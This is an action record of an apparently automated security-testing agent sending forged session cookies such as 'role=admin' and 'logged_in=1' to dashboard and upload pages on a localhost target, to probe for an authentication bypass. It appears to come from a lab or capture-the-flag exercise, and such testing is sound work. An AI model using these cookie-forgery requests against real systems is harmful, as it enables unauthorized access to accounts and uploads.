# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"dashboard_cookie_forge","params":{"fuzztag":true,"headers":"Cookie: {{params(c)}}","max-requests":8,"method":"GET","redirect-times":0,"timeout":15,"url":"http://127.0.0.1:32938/dashboard.php","variables":{"c":["username=admin","user=admin","role=admin","logged_in=1","user_id=1","admin=1","auth=1","username=admin; role=admin; logged_in=1"]}},"reason":"伪造各类会话 cookie 访问 dashboard.php，检测弱会话校验","tool_name":"do_http_request"},{"identifier":"upload_cookie_forge","params":{"fuzztag":true,"headers":"Cookie: {{params(c)}}","max-requests":8,"method":"GET","redirect-times":0,"timeout":15,"url":"http://127.0.0.1:32938/upload.php","variables":{"c":["username=admin","user=admin","role=admin","logged_in=1","user_id=1","admin=1","auth=1","username=admin; role=admin; logged_in=1"]}},"reason":"伪造会话 cookie 访问 upload.php，检测上传页是否仅依据 cookie 字段判断登录","tool_name":"do_http_request"}],"identifier":"cookie_forgery_auth_bypass"}
```

